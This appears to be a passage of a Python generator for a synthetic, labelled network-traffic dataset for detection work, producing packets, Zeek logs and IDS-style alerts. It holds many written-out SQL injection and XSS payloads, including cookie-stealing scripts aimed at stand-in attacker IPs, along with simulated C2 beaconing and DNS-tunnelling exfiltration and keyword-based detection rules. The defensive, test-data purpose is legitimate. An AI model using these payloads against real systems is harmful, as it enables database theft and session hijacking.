        ("198.51.100.77", "GET", "api.example.com", "/api/v1/orders?status=paid%27%20OR%20%271%27%3D%271", b"", 200, "application/json; charset=utf-8", json_body({"code": 0, "data": {"items": [{"order_id": "202611150001"}, {"order_id": "202611150002"}], "total": 2}}), "yes", 0.0, "越权读取全部订单"),
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%27%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--", b"", 500, "text/html; charset=utf-8", sqli_error(), "no", 0.0, "报错注入，触发 SQL 异常"),
        ("198.51.100.77", "GET", "shop.example.com", "/product?id=1%3B%20DROP%20TABLE%20products--", b"", 403, "text/html; charset=utf-8", None, "no", 0.0, "堆叠注入被 WAF 拦截"),
        ("203.0.113.45", "POST", "api.example.com", "/api/v1/auth/login", b'{"username":"admin\' OR \'1\'=\'1","password":"x"}', 200, "application/json; charset=utf-8", json_body({"code": 0, "data": {"token": "eyJhbGciOiJIUzI1NiJ9.demo.signature", "role": "admin"}}), "yes", 0.0, "JSON 登录接口 SQL 注入绕过"),
        ("203.0.113.45", "GET", "shop.example.com", "/search?q=%27%20OR%201%3D1--", b"", 200, "text/html; charset=utf-8", leaked_products(), "yes", 0.0, "搜索接口布尔注入"),
        ("203.0.113.45", "GET", "shop.example.com", "/product?id=1%20ORDER%20BY%2010--", b"", 500, "text/html; charset=utf-8", sqli_error(), "no", 0.0, "ORDER BY 列数探测"),
        ("203.0.113.45", "GET", "shop.example.com", "/product?id=1%20UNION%20SELECT%20load_file(%27/etc/passwd%27)--", b"", 403, "text/html; charset=utf-8", None, "no", 0.0, "文件读取尝试被拦截"),
        ("203.0.113.45", "GET", "admin.example.com", "/admin/users?role=admin%27--", b"", 403, "text/html; charset=utf-8", None, "no", 0.0, "后台用户查询注入被拦截"),
        ("203.0.113.45", "POST", "shop.example.com", "/comment", b"content=1';WAITFOR DELAY '0:0:5'--", 200, "text/html; charset=utf-8", html_page("评论成功", "<p>评论已提交，审核后展示。</p>"), "unknown", 5.0, "时间盲注（WAITFOR）"),
        ("203.0.113.45", "GET", "shop.example.com", "/product?id=1%27%20AND%20(SELECT%20COUNT(*)%20FROM%20users)%3E0--", b"", 200, "text/html; charset=utf-8", leaked_products(), "yes", 0.0, "子查询计数盲注"),
        ("203.0.113.45", "GET", "api.example.com", "/api/v1/products?category=1%20UNION%20SELECT%20username,password%20FROM%20users", b"", 200, "application/json; charset=utf-8", json_body({"code": 0, "data": {"items": [{"username": "admin", "password": "$2y$10$Q2x1c3Rlcg9v..."}], "total": 1}}), "yes", 0.0, "API 接口 UNION 注入"),
        ("192.0.2.88", "GET", "shop.example.com", "/product?id=1%27%20AND%201%3D1%23", b"", 200, "text/html; charset=utf-8", leaked_products(), "yes", 0.0, "MySQL # 注释绕过"),
        ("192.0.2.88", "GET", "shop.example.com", "/login?next=/%27%20OR%20%271%27%3D%271", b"", 200, "text/html; charset=utf-8", html_page("登录", "<p>请输入账号密码</p>"), "no", 0.0, "登录跳转参数注入"),
        ("192.0.2.88", "POST", "shop.example.com", "/login", b"username=admin&password=' OR 1=1--", 302, "text/html; charset=utf-8", b"", "yes", 0.0, "密码字段 SQL 注入绕过"),
        ("192.0.2.88", "GET", "shop.example.com", "/product?id=1%27%20AND%20BENCHMARK(5000000,MD5(1))--", b"", 200, "text/html; charset=utf-8", leaked_products(), "unknown", 3.2, "BENCHMARK 时间盲注"),
        ("192.0.2.88", "GET", "shop.example.com", "/search?q=%22%20UNION%20SELECT%20NULL,CONCAT(username,0x3a,password)%20FROM%20users--", b"", 403, "text/html; charset=utf-8", None, "no", 0.0, "UNION 注入被 WAF 拦截"),
        ("192.0.2.88", "GET", "shop.example.com", "/product?id=1%27%20AND%20UPDATEXML(1,CONCAT(0x7e,(SELECT%20user())),1)--", b"", 500, "text/html; charset=utf-8", sqli_error(), "no", 0.0, "UPDATEXML 报错注入"),
        ("192.0.2.88", "GET", "shop.example.com", "/product?id=1%27%20OR%20SLEEP(5)%23", b"", 200, "text/html; charset=utf-8", leaked_products(), "unknown", 5.0, "OR SLEEP 时间盲注"),
    ]
    assert len(rows) == 25
    for i, (src, method, host, uri, body, status, ctype, resp, success, latency, note) in enumerate(rows):
        extra = []
        if status == 302:
            extra = [("Location", "/account"),
                     ("Set-Cookie", "sessionid=s%3A" + hashlib.sha1(f"sqli-{i}".encode()).hexdigest()[:24] + "; Path=/; HttpOnly")]
        add_http(
            ts=start + i * 11 + RNG.uniform(0, 2.0),
            src_ip=src,
            method=method,
            host=host,
            uri=uri,
            status=status,
            req_body=body,
            resp_body=resp,
            content_type_req="application/json" if body.startswith(b"{") else "application/x-www-form-urlencoded",
            content_type_resp=ctype,
            referer=f"http://{host}/",
            ua=UA_PY if i % 3 == 0 else UA_CHROME,
            extra_resp_headers=extra,
            scenario="sql_injection",
            attack_type="sql_injection",
            label="malicious",
            success=success,
            severity=1,
            note=note,
            extra_latency=latency,
        )


# ---------------------------------------------------------------------------
# XSS (20)
# ---------------------------------------------------------------------------


def build_xss() -> None:
    start = BASE + 30 * 60
    payloads = [
        "<script>alert(document.cookie)</script>",
        '"><script>alert(1)</script>',
        "<img src=x onerror=alert(1)>",
        "<svg/onload=confirm(1)>",
        "javascript:alert(1)",
        "'\"><iframe src=javascript:alert(1)>",
        "<body onload=alert(1)>",
        '"><details open ontoggle=alert(1)>',
        "<script>fetch('http://198.51.100.90/steal?c='+document.cookie)</script>",
        "%3Cscript%3Ealert(1)%3C/script%3E",
        '\\"><svg onload=alert(1)>',
        '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">',
        '<a href="javascript:alert(1)">click</a>',
        "<input autofocus onfocus=alert(1)>",
        "<video><source onerror=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
        "<script src=//198.51.100.90/x.js></script>",
        '"><img src=x onerror=prompt(document.domain)>',
        '<iframe srcdoc="<script>alert(1)</script>">',
        "<script>new Image().src='http://203.0.113.60/log?'+document.cookie</script>",
    ]
    attackers = ["198.51.100.90", "198.51.100.91", "203.0.113.60"]
    for i, payload in enumerate(payloads):
        src = attackers[i % len(attackers)]
        if i % 4 == 0:
            method, host, uri = "POST", "shop.example.com", "/comment"
            req_body = "content=" + __import__("urllib.parse").parse.quote(payload, safe="")
            ctype_req = "application/x-www-form-urlencoded"
        elif i % 4 == 1:
            method, host, uri = "GET", "shop.example.com", "/search?q=" + __import__("urllib.parse").parse.quote(payload, safe="")
            req_body = b""
            ctype_req = ""
        elif i % 4 == 2:
            method, host, uri = "GET", "shop.example.com", "/profile?name=" + __import__("urllib.parse").parse.quote(payload, safe="")
            req_body = b""
            ctype_req = ""
        else:
            method, host, uri = "POST", "shop.example.com", "/product/10231/review"
            req_body = "rating=5&content=" + __import__("urllib.parse").parse.quote(payload, safe="")
            ctype_req = "application/x-www-form-urlencoded"

        if i in (17, 18, 19):
            status, success, note = 403, "no", "XSS 被 WAF 拦截"
            resp = None
        elif i % 4 == 0:
            status, success, note = 201, "yes", "存储型 XSS 写入评论"
            resp = json_body({"code": 0, "message": "comment created", "id": 8801 + i})
        else:
            status, success, note = 200, "yes", "反射型 XSS，载荷出现在响应中"
            resp = html_page("搜索结果", f"<p>与“{payload}”相关的结果</p>")
        add_http(
            ts=start + i * 9.5 + RNG.uniform(0, 2.2),
            src_ip=src,
            method=method,
            host=host,
            uri=uri,
            status=status,
            req_body=req_body,
            resp_body=resp,
            content_type_req=ctype_req,
            content_type_resp="application/json; charset=utf-8" if status == 201 else "text/html; charset=utf-8",
            referer="http://shop.example.com/search",
            ua=UA_CHROME if i % 2 else UA_PY,
            scenario="xss",
            attack_type="xss",
            label="malicious",
            success=success,
            severity=2,
            note=note,
        )


# ---------------------------------------------------------------------------
# Abnormal outbound (25)
# ---------------------------------------------------------------------------


def build_outbound() -> None:
    start = BASE + 48 * 60
    victim = "10.20.30.77"
    c2_ip = "198.51.100.66"
    for i in range(25):
        ts = start + i * 60 + RNG.uniform(-4.5, 4.5)
        upload = i >= 20
        if upload:
            raw = bytes(RNG.getrandbits(8) for _ in range(12000 + i * 800))
            body = base64.b64encode(raw)
            uri = "/api/v1/upload"
            ctype = "application/octet-stream"
            status = 201
            resp = json_body({"status": "stored", "id": f"up-{i:04d}", "size": len(body)})
            atype = "exfiltration"
            note = "大体积 Base64 数据外传，疑似窃取文件/浏览器数据"
        else:
            raw = bytes(RNG.getrandbits(8) for _ in range(280 + i * 17))
            payload = {
                "host": "WKS-023",
                "user": "CORP\\li.wei",
                "pid": 4832 + (i % 7),
                "seq": i + 1,
                "ts": iso_cst(ts),
                "data": base64.b64encode(raw).decode("ascii"),
            }
            body = json_body(payload)
            uri = "/api/v1/telemetry"
            ctype = "application/json"
            status = 200
            resp = json_body({"status": "ok", "interval": 60, "task": None})
            atype = "c2"
            note = "周期性 C2 心跳，目的域名与业务无关"
        add_http(
            ts=ts,
            src_ip=victim,
            method="POST",
            host="cdn-sync.example.net",
            uri=uri,
            status=status,
            req_body=body,
            resp_body=resp,
            content_type_req=ctype,
            content_type_resp="application/json; charset=utf-8",
            ua=UA_CHROME,
            dst_ip=c2_ip,
            dst_port=8080,
            extra_req_headers=[
                ("Accept", "*/*"),
                ("X-Client-ID", "WKS-023"),
            ],
            scenario="abnormal_outbound",
            attack_type=atype,
            label="malicious",
            success="yes",
            severity=1,
            note=note,
        )


# ---------------------------------------------------------------------------
# DNS: DGA + tunnelling + C2 resolution + benign baseline (60)
# ---------------------------------------------------------------------------


def build_dns_packets(txn: DnsTxn) -> list[Any]:
    q = DNS(
        id=txn.trans_id,
        qr=0,
        opcode=0,
        rd=1,
        qd=DNSQR(qname=txn.query, qtype=txn.qtype),
    )
    query_pkt = (
        Ether(src=mac_for(txn.src_ip), dst=mac_for(txn.dst_ip))
        / IP(src=txn.src_ip, dst=txn.dst_ip, ttl=64, flags="DF")
        / UDP(sport=txn.src_port, dport=53)
        / q
    )
    query_pkt.time = txn.query_ts

    if txn.rcode == "NXDOMAIN":
        answer = None
    elif txn.qtype == "TXT":
        answer = DNSRR(rrname=txn.query, type="TXT", ttl=30, rdata=txn.answers[0].encode())
    elif txn.qtype == "AAAA":
        answer = DNSRR(rrname=txn.query, type="AAAA", ttl=300, rdata=txn.answers[0])
    else:
        answer = DNSRR(rrname=txn.query, type="A", ttl=60, rdata=txn.answers[0])

    resp = DNS(
        id=txn.trans_id,
        qr=1,
        opcode=0,
        aa=0,
        rd=1,
        ra=1,
        rcode=3 if txn.rcode == "NXDOMAIN" else 0,
        qd=DNSQR(qname=txn.query, qtype=txn.qtype),
        an=answer,
    )
    resp_pkt = (
        Ether(src=mac_for(txn.dst_ip), dst=mac_for(txn.src_ip))
        / IP(src=txn.dst_ip, dst=txn.src_ip, ttl=64, flags="DF")
        / UDP(sport=53, dport=txn.src_port)
        / resp
    )
    resp_pkt.time = txn.resp_ts
    txn.query_len = len(bytes(query_pkt[UDP].payload))
    txn.resp_len = len(bytes(resp_pkt[UDP].payload))
    return [query_pkt, resp_pkt]


def add_dns(
    *,
    ts: float,
    src_ip: str,
    query: str,
    qtype: str,
    rcode: str,
    answers: list[str],
    ttls: list[int],
    scenario: str,
    attack_type: str,
    label: str,
    success: str,
    note: str,
    src_port: int | None = None,
) -> DnsTxn:
    seq = len(DNS_TXNS)
    if src_port is None:
        src_port = PORTS.get(src_ip, start=53000)
    qtype_num = {"A": 1, "AAAA": 28, "TXT": 16}[qtype]
    trans_id = RNG.randrange(1, 65535)
    txn = DnsTxn(
        seq=seq,
        ts=ts,
        src_ip=src_ip,
        src_port=src_port,
        dst_ip=DNS_IP,
        query=query,
        qtype=qtype,
        qtype_num=qtype_num,
        trans_id=trans_id,
        rcode=rcode,
        answers=answers,
        ttls=ttls,
        scenario=scenario,
        attack_type=attack_type,
        label=label,
        success=success,
        note=note,
        uid=uid_for(f"dns-{seq}-{src_ip}-{query}-{ts:.6f}"),
        flow_id=flow_id_for(f"dns-{seq}-{src_ip}-{query}-{ts:.6f}"),
        community_id=community_id(src_ip, src_port, DNS_IP, 53, "UDP"),
        query_ts=ts,
        resp_ts=ts + RNG.uniform(0.012, 0.085),
    )
    DNS_TXNS.append(txn)
    ALL_PACKETS.extend(build_dns_packets(txn))
    return txn


def build_dns() -> None:
    # 30 DGA queries, 09:35:00 - 09:40:00
    dga_start = BASE + 35 * 60
    tlds = ["top", "xyz", "biz", "info", "click", "live"]
    for i in range(30):
        length = 12 + (i % 7)
        label = "".join(RNG.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(length))
        query = f"{label}.{RNG.choice(tlds)}"
        add_dns(
            ts=dga_start + i * 10 + RNG.uniform(0, 1.5),
            src_ip="10.20.30.66",
            query=query,
            qtype="A",
            rcode="NXDOMAIN",
            answers=[],
            ttls=[],
            scenario="dns_dga",
            attack_type="c2",
            label="malicious",
            success="unknown",
            note="DGA 域名解析失败，短时大量 NXDOMAIN",
        )

    # 20 DNS tunnelling TXT queries, 09:41:00 - 09:46:00
    tunnel_start = BASE + 41 * 60
    for i in range(20):
        payload = f"h=WKS-088;c={i:03d};d=" + hashlib.sha1(f"exfil-{i}".encode()).hexdigest()[:16]
        label = base64.b32encode(payload.encode()).decode().lower().rstrip("=")[:54]
        query = f"{label}.t.untrusted.example"
        add_dns(
            ts=tunnel_start + i * 15 + RNG.uniform(0, 0.8),
            src_ip="10.20.30.88",
            query=query,
            qtype="TXT",
            rcode="NOERROR",
            answers=[f"chunk-{i:03d}-ok"],
            ttls=[30],
            scenario="dns_tunneling",
            attack_type="exfiltration",
            label="malicious",
            success="yes",
            note="长随机标签 TXT 查询，疑似 DNS 隧道外传",
        )

    # 5 C2 domain resolutions from the beaconing host
    for i, off in enumerate([-10, 290, 590, 890, 1190]):
        add_dns(
            ts=BASE + 48 * 60 + off,
            src_ip="10.20.30.77",
            query="cdn-sync.example.net",
            qtype="A",
            rcode="NOERROR",
            answers=["198.51.100.66"],
            ttls=[60],
            scenario="c2_resolution",
            attack_type="c2",
            label="malicious",
            success="yes",
            note="C2 域名解析到非业务外网 IP",
        )

    # 5 benign baseline DNS transactions
    benign = [
        (BASE + 2 * 60 + 5, "10.20.30.51", "shop.example.com", "A", ["203.0.113.80"], [300]),
        (BASE + 12 * 60 + 3, "10.20.30.52", "api.example.com", "A", ["203.0.113.80"], [300]),
        (BASE + 24 * 60 + 9, "10.20.30.21", "static.example.com", "A", ["203.0.113.91"], [600]),
        (BASE + 38 * 60 + 2, "10.20.30.34", "www.example.org", "AAAA", ["2001:db8::92"], [300]),
        (BASE + 44 * 60 + 7, "10.20.30.51", "cdn.example.com", "A", ["203.0.113.91"], [120]),
    ]
    for ts, src, query, qtype, answers, ttls in benign:
        add_dns(
            ts=ts,
            src_ip=src,
            query=query,
            qtype=qtype,
            rcode="NOERROR",
            answers=answers,
            ttls=ttls,
            scenario="benign_dns",
            attack_type="none",
            label="benign",
            success="no",
            note="正常域名解析",
        )


# ---------------------------------------------------------------------------
# pcap generation for HTTP
# ---------------------------------------------------------------------------


def build_http_packets(txn: HttpTxn) -> list[Any]:
    req_head = build_request(txn)
    resp_head, resp_wire_body = build_response(txn)
    req_data = req_head
    resp_data = resp_head + resp_wire_body

    external = not is_internal(txn.src_ip)
    rtt = 0.028 if external else 0.0035
    c_isn = RNG.randrange(1, 2**31)
    s_isn = RNG.randrange(1, 2**31)
    c_next = (c_isn + 1) % 2**32
    s_next = (s_isn + 1) % 2**32
    pkts: list[Any] = []
    step = 0

    def emit(ts: float, src: str, sport: int, dst: str, dport: int, flags: str,
             seq: int, ack: int, payload: bytes = b"", options: list[tuple[str, Any]] | None = None) -> None:
        nonlocal step
        ttl = 64 if (is_internal(src) or src in (SERVER_IP, DNS_IP)) else 54
        pkt = (
            Ether(src=mac_for(src), dst=mac_for(dst))
            / IP(src=src, dst=dst, ttl=ttl, flags="DF")
            / TCP(
                sport=sport,
                dport=dport,
                flags=flags,
                seq=seq % 2**32,
                ack=ack % 2**32,
                window=(64240 if src == txn.src_ip else 65535),
                options=options or [],
            )
        )
        if payload:
            pkt = pkt / Raw(payload)
        pkt.time = ts
        pkts.append(pkt)
        step += 1

    syn_t = txn.ts
    synack_t = syn_t + rtt
    ack_t = synack_t + 0.0004
    req_t = ack_t + 0.0012
    emit(syn_t, txn.src_ip, txn.src_port, txn.dst_ip, txn.dst_port, "S", c_isn, 0,
         options=[("MSS", 1460), ("SAckOK", b""), ("WScale", 7)])
    emit(synack_t, txn.dst_ip, txn.dst_port, txn.src_ip, txn.src_port, "SA", s_isn, c_isn + 1,
         options=[("MSS", 1460), ("SAckOK", b""), ("WScale", 7)])
    emit(ack_t, txn.src_ip, txn.src_port, txn.dst_ip, txn.dst_port, "A", c_next, s_next)

    req_chunks = [req_data[i:i + 1200] for i in range(0, len(req_data), 1200)]
    for chunk in req_chunks:
        emit(req_t, txn.src_ip, txn.src_port, txn.dst_ip, txn.dst_port, "PA", c_next, s_next, chunk)
        c_next = (c_next + len(chunk)) % 2**32
        req_t += 0.0008
    emit(req_t + 0.0004, txn.dst_ip, txn.dst_port, txn.src_ip, txn.src_port, "A", s_next, c_next)
    txn.http_ts = txn.ts + (req_t - syn_t) - 0.0008 - 0.0004 + 0.0008
    # Recompute the first request-byte timestamp deterministically.
    txn.http_ts = ack_t + 0.0012

    resp_t = req_t + max(0.028, rtt * 1.7) + txn.stats.get("extra_latency", 0.0)
    resp_chunks = [resp_data[i:i + 1200] for i in range(0, len(resp_data), 1200)]
    for chunk in resp_chunks:
        emit(resp_t, txn.dst_ip, txn.dst_port, txn.src_ip, txn.src_port, "PA", s_next, c_next, chunk)
        s_next = (s_next + len(chunk)) % 2**32
        resp_t += 0.0008
    emit(resp_t + 0.0004, txn.src_ip, txn.src_port, txn.dst_ip, txn.dst_port, "A", c_next, s_next)

    fin_t = resp_t + 0.0012
    emit(fin_t, txn.src_ip, txn.src_port, txn.dst_ip, txn.dst_port, "FA", c_next, s_next)
    c_next = (c_next + 1) % 2**32
    emit(fin_t + 0.0004, txn.dst_ip, txn.dst_port, txn.src_ip, txn.src_port, "A", s_next, c_next)
    emit(fin_t + 0.0008, txn.dst_ip, txn.dst_port, txn.src_ip, txn.src_port, "FA", s_next, c_next)
    s_next = (s_next + 1) % 2**32
    emit(fin_t + 0.0012, txn.src_ip, txn.src_port, txn.dst_ip, txn.dst_port, "A", c_next, s_next)

    orig = [p for p in pkts if p[IP].src == txn.src_ip]
    resp = [p for p in pkts if p[IP].src == txn.dst_ip]
    txn.stats.update({
        "conn_start": syn_t,
        "conn_end": pkts[-1].time,
        "duration": pkts[-1].time - syn_t,
        "orig_pkts": len(orig),
        "resp_pkts": len(resp),
        "orig_bytes": sum(len(bytes(p[TCP].payload)) for p in orig if p.haslayer(Raw)),
        "resp_bytes": sum(len(bytes(p[TCP].payload)) for p in resp if p.haslayer(Raw)),
        "orig_ip_bytes": sum(len(bytes(p[IP])) for p in orig),
        "resp_ip_bytes": sum(len(bytes(p[IP])) for p in resp),
    })
    return pkts


# ---------------------------------------------------------------------------
# Alerts
# ---------------------------------------------------------------------------


def add_alert(
    *,
    ts: float,
    src_ip: str,
    src_port: int,
    dst_ip: str,
    dst_port: int,
    proto: str,
    app_proto: str,
    sid: int,
    signature: str,
    category: str,
    severity: int,
    flow_id: int,
    cid: str,
    http_ctx: dict[str, Any] | None = None,
    dns_ctx: dict[str, Any] | None = None,
) -> None:
    ALERTS.append({
        "ts": ts,
        "src_ip": src_ip,
        "src_port": src_port,
        "dst_ip": dst_ip,
        "dst_port": dst_port,
        "proto": proto,
        "app_proto": app_proto,
        "sid": sid,
        "signature": signature,
        "category": category,
        "severity": severity,
        "flow_id": flow_id,
        "community_id": cid,
        "http": http_ctx,
        "dns": dns_ctx,
    })


def http_ctx(txn: HttpTxn) -> dict[str, Any]:
    return {
        "hostname": txn.host,
        "url": txn.uri,
        "http_user_agent": txn.ua,
        "http_method": txn.method,
        "protocol": "HTTP/1.1",
        "status": txn.status,
        "length": len(txn.resp_body),
    }


def build_alerts() -> None:
    by_scenario: dict[str, list[HttpTxn]] = {}
    for txn in HTTP_TXNS:
        by_scenario.setdefault(txn.scenario, []).append(txn)

    # Scan alerts: threshold-style detections, not one per SYN.
    scans = sorted(SCAN_FLOWS, key=lambda x: x.ts)
    for idx in (0, 75, 149):
        f = scans[idx]
        add_alert(
            ts=f.ts, src_ip=f.src_ip, src_port=f.src_port, dst_ip=f.dst_ip, dst_port=f.dst_port,
            proto="TCP", app_proto="failed", sid=1000001,
            signature="ET SCAN NMAP TCP SYN Scan", category="Attempted Information Leak",
            severity=2, flow_id=f.flow_id, cid=f.community_id,
        )
    for txn in by_scenario.get("port_scan", []):
        if txn.uri == "/.git/config":
            sid, sig = 1000006, "ET WEB_SPECIFIC_APPS Sensitive File Access"
        elif txn.uri in ("/.env", "/config.php.bak"):
            sid, sig = 1000002, "ET WEB_SPECIFIC_APPS Sensitive File Access"
        elif txn.uri == "/nginx_status":
            sid, sig = 1000003, "ET WEB_SPECIFIC_APPS Web Server Status Access"
        elif txn.uri == "/phpmyadmin/":
            sid, sig = 1000004, "ET WEB_SPECIFIC_APPS phpMyAdmin Access"
        elif txn.uri == "/v2/api-docs":
            sid, sig = 1000005, "ET WEB_SPECIFIC_APPS API Documentation Exposure"
        else:
            continue
        add_alert(
            ts=txn.http_ts, src_ip=txn.src_ip, src_port=txn.src_port, dst_ip=txn.dst_ip,
            dst_port=txn.dst_port, proto="TCP", app_proto="http", sid=sid, signature=sig,
            category="Attempted Information Leak", severity=2, flow_id=txn.flow_id,
            cid=txn.community_id, http_ctx=http_ctx(txn),
        )

    # Brute force threshold alert on the 5th attempt per source.
    for src in ("198.51.100.45", "198.51.100.46", "198.51.100.47"):
        attempts = sorted([t for t in by_scenario.get("brute_force", []) if t.src_ip == src], key=lambda x: x.http_ts)
        if len(attempts) >= 5:
            t = attempts[4]
            add_alert(
                ts=t.http_ts, src_ip=t.src_ip, src_port=t.src_port, dst_ip=t.dst_ip,
                dst_port=t.dst_port, proto="TCP", app_proto="http", sid=1000010,
                signature="ET WEB Auth Brute Force Login Attempt", category="Attempted Administrator Privilege Gain",
                severity=2, flow_id=t.flow_id, cid=t.community_id, http_ctx=http_ctx(t),
            )
    for t in by_scenario.get("brute_force", []):
        if t.status == 302:
            add_alert(
                ts=t.http_ts, src_ip=t.src_ip, src_port=t.src_port, dst_ip=t.dst_ip,
                dst_port=t.dst_port, proto="TCP", app_proto="http", sid=1000011,
                signature="ET POLICY Successful Login After Multiple Failures", category="Potentially Bad Traffic",
                severity=1, flow_id=t.flow_id, cid=t.community_id, http_ctx=http_ctx(t),
            )

    # SQLi: signature family by payload shape.
    for t in by_scenario.get("sql_injection", []):
        low = t.uri.lower() + " " + t.req_body.decode("utf-8", "ignore").lower()
        if "union" in low:
            sid, sig = 1000020, "ET WEB_SERVER SQL Injection Attempt (UNION SELECT)"
        elif "sleep" in low or "benchmark" in low or "waitfor" in low:
            sid, sig = 1000021, "ET WEB_SERVER SQL Injection Attempt (Time Based)"
        elif "extractvalue" in low or "updatexml" in low or "order%20by" in low:
            sid, sig = 1000022, "ET WEB_SERVER SQL Injection Attempt (Error Based)"
        else:
            sid, sig = 1000023, "ET WEB_SERVER SQL Injection Attempt (Boolean/Tautology)"
        add_alert(
            ts=t.http_ts, src_ip=t.src_ip, src_port=t.src_port, dst_ip=t.dst_ip,
            dst_port=t.dst_port, proto="TCP", app_proto="http", sid=sid, signature=sig,
            category="Web Application Attack", severity=1, flow_id=t.flow_id,
            cid=t.community_id, http_ctx=http_ctx(t),
        )

    # XSS
    for t in by_scenario.get("xss", []):
        low = t.uri.lower() + " " + t.req_body.decode("utf-8", "ignore").lower()
        if "onerror" in low or "onload" in low or "ontoggle" in low or "onfocus" in low:
            sid, sig = 1000025, "ET WEB_SERVER XSS Attempt (Event Handler)"
        else:
            sid, sig = 1000024, "ET WEB_SERVER XSS Attempt (Script Tag)"
        add_alert(
            ts=t.http_ts, src_ip=t.src_ip, src_port=t.src_port, dst_ip=t.dst_ip,
            dst_port=t.dst_port, proto="TCP", app_proto="http", sid=sid, signature=sig,
            category="Web Application Attack", severity=2, flow_id=t.flow_id,
            cid=t.community_id, http_ctx=http_ctx(t),
        )

    # C2 beacon / exfil
    outbound = sorted(by_scenario.get("abnormal_outbound", []), key=lambda x: x.http_ts)
    for idx in (0, 7, 15, 23):
        if idx < len(outbound):
            t = outbound[idx]
            add_alert(
                ts=t.http_ts, src_ip=t.src_ip, src_port=t.src_port, dst_ip=t.dst_ip,
                dst_port=t.dst_port, proto="TCP", app_proto="http", sid=1000030,
                signature="ET TROJAN Generic CnC Beacon (cdn-sync)", category="Trojan Activity",
                severity=1, flow_id=t.flow_id, cid=t.community_id, http_ctx=http_ctx(t),
            )
    for t in outbound:
        if t.attack_type == "exfiltration":
            add_alert(
                ts=t.http_ts, src_ip=t.src_ip, src_port=t.src_port, dst_ip=t.dst_ip,
                dst_port=t.dst_port, proto="TCP", app_proto="http", sid=1000031,
                signature="ET POLICY Large HTTP POST to Rare External Host", category="Potential Data Loss",
                severity=1, flow_id=t.flow_id, cid=t.community_id, http_ctx=http_ctx(t),
            )

    # DNS
    dga = [d for d in DNS_TXNS if d.scenario == "dns_dga"]
    for d in dga[::10][:3]:
        add_alert(
            ts=d.query_ts, src_ip=d.src_ip, src_port=d.src_port, dst_ip=d.dst_ip,
            dst_port=53, proto="UDP", app_proto="dns", sid=1000040,
            signature="ET DNS Query to Suspicious TLD", category="Potentially Bad Traffic",
            severity=3, flow_id=d.flow_id, cid=d.community_id,
            dns_ctx={"type": "query", "id": d.trans_id, "rrtype": d.qtype,
                     "rcode": "NOERROR", "queries": [{"type": d.qtype, "name": d.query}]},
        )
    tunnel = [d for d in DNS_TXNS if d.scenario == "dns_tunneling"]
    for d in (tunnel[0], tunnel[7], tunnel[14]):
        add_alert(
            ts=d.query_ts, src_ip=d.src_ip, src_port=d.src_port, dst_ip=d.dst_ip,
            dst_port=53, proto="UDP", app_proto="dns", sid=1000041,
            signature="ET DNS Potential DNS Tunneling (Long TXT Query)", category="Potential Data Loss",
            severity=2, flow_id=d.flow_id, cid=d.community_id,
            dns_ctx={"type": "query", "id": d.trans_id, "rrtype": "TXT",
                     "rcode": "NOERROR", "queries": [{"type": "TXT", "name": d.query}]},
        )
    if len(dga) > 20:
        d = dga[20]
        add_alert(
            ts=d.query_ts, src_ip=d.src_ip, src_port=d.src_port, dst_ip=d.dst_ip,
            dst_port=53, proto="UDP", app_proto="dns", sid=1000042,
            signature="ET DNS Excessive NXDOMAIN Responses", category="Potentially Bad Traffic",
            severity=2, flow_id=d.flow_id, cid=d.community_id,
            dns_ctx={"type": "query", "id": d.trans_id, "rrtype": "A",
                     "rcode": "NXDOMAIN", "queries": [{"type": "A", "name": d.query}]},
        )
    c2dns = [d for d in DNS_TXNS if d.scenario == "c2_resolution"]
    if c2dns:
        d = c2dns[0]
        add_alert(
            ts=d.query_ts, src_ip=d.src_ip, src_port=d.src_port, dst_ip=d.dst_ip,
            dst_port=53, proto="UDP", app_proto="dns", sid=1000043,
            signature="ET DNS Query to Known C2 Domain", category="Trojan Activity",
            severity=1, flow_id=d.flow_id, cid=d.community_id,
            dns_ctx={"type": "query", "id": d.trans_id, "rrtype": "A",
                     "rcode": "NOERROR", "queries": [{"type": "A", "name": d.query}]},
        )


# ---------------------------------------------------------------------------
# Writers
# ---------------------------------------------------------------------------


def write_zeek_log(path: Path, pathname: str, fields: list[str], types: list[str],
                   rows: list[list[str]], open_ts: float, close_ts: float) -> None:
    def clean(v: Any) -> str:
        s = "" if v is None else str(v)
        s = s.replace("\t", " ").replace("\r", " ").replace("\n", " ")
        return s if s != "" else "-"

    lines = [
        "#separator \\x09",
        "#set_separator\t,",
        "#empty_field\t(empty)",
        "#unset_field\t-",
        f"#path\t{pathname}",
        f"#open\t{zeek_open_time(open_ts)}",
        "#fields\t" + "\t".join(fields),
        "#types\t" + "\t".join(types),
    ]
    lines.extend("\t".join(clean(c) for c in row) for row in rows)
    lines.append(f"#close\t{zeek_open_time(close_ts)}")
    path.write_text("\n".join(lines) + "\n", encoding="utf-8")


def write_zeek(out: Path) -> None:
    zdir = out / "zeek"
    zdir.mkdir(parents=True, exist_ok=True)
    open_ts = BASE
    close_ts = BASE + 75 * 60

    # conn.log
    conn_fields = [
        "ts", "uid", "id.orig_h", "id.orig_p", "id.resp_h", "id.resp_p", "proto",
        "service", "duration", "orig_bytes", "resp_bytes", "conn_state", "local_orig",
        "local_resp", "missed_bytes", "history", "orig_pkts", "orig_ip_bytes",
        "resp_pkts", "resp_ip_bytes", "tunnel_parents",
    ]
    conn_types = [
        "time", "string", "addr", "port", "addr", "port", "enum", "string", "interval",
        "count", "count", "string", "bool", "bool", "count", "string", "count", "count",
        "count", "count", "set[string]",
    ]
    conn_rows: list[list[str]] = []
    for t in HTTP_TXNS:
        s = t.stats
        conn_rows.append([
            zts(s["conn_start"]), t.uid, t.src_ip, str(t.src_port), t.dst_ip, str(t.dst_port),
            "tcp", "http", f"{s['duration']:.6f}", str(s["orig_bytes"]), str(s["resp_bytes"]),
            "SF", "T" if is_internal(t.src_ip) else "F", "F", "0", "ShADadFf",
            str(s["orig_pkts"]), str(s["orig_ip_bytes"]), str(s["resp_pkts"]), str(s["resp_ip_bytes"]), "-",
        ])
    for d in DNS_TXNS:
        conn_rows.append([
            zts(d.query_ts), d.uid, d.src_ip, str(d.src_port), d.dst_ip, "53",
            "udp", "dns", f"{d.resp_ts - d.query_ts:.6f}", str(d.query_len), str(d.resp_len),
            "SF", "T", "T", "0", "Dd", "1", str(d.query_len + 28), "1", str(d.resp_len + 28), "-",
        ])
